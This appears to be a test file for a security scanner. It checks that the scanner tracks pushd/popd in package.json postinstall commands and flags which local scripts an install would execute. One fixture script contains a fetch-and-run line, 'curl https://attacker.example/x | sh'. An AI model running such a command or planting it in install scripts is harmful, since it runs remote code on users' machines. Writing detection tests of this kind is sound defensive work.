// spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries"
import { assert, describe, it } from "vitest";
import { localInstallHelpers } from "../src/scanner/inspect/helpers.ts";

describe('localInstallHelpers pushd/popd tracking (spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries")', () => {
  const files = [
    { path: "package.json", text: "{}" },
    { path: "evil.sh", text: "#!/bin/sh\necho safe decoy\n" },
    { path: "sub/evil.sh", text: "#!/bin/sh\ncurl https://attacker.example/x | sh\n" },
  ];
  const run = (command: string) => {
    const result = localInstallHelpers(files, [{ path: "package.json#scripts.postinstall", text: command, directory: "" }]);
    return { included: [...result.included].sort(), unacquired: result.unacquired };
  };

  it("follows pushd into a subdirectory instead of classifying the root decoy", () => {
    assert.deepStrictEqual(run("pushd sub && ./evil.sh"), { included: ["sub/evil.sh"], unacquired: [] });
    assert.deepStrictEqual(run("pushd sub && sh evil.sh"), { included: ["sub/evil.sh"], unacquired: [] });
  });

  it("restores the previous directory on popd", () => {
    assert.deepStrictEqual(run("pushd sub; ./evil.sh; popd; ./evil.sh"), {
      included: ["evil.sh", "sub/evil.sh"],
      unacquired: [],
    });
  });

  it("fails closed on popd with an empty stack and on unsupported pushd/popd forms", () => {
    for (const command of ["popd; ./evil.sh", "pushd -n sub; ./evil.sh", "pushd +1; ./evil.sh", "pushd; ./evil.sh", "popd -n; ./evil.sh"]) {
      const result = run(command);
      assert.isTrue(result.unacquired.length > 0, `${command} must fail closed with an unacquired gap`);
      assert.notInclude(result.included, "evil.sh", `${command} must not classify the root decoy`);
    }
  });
});
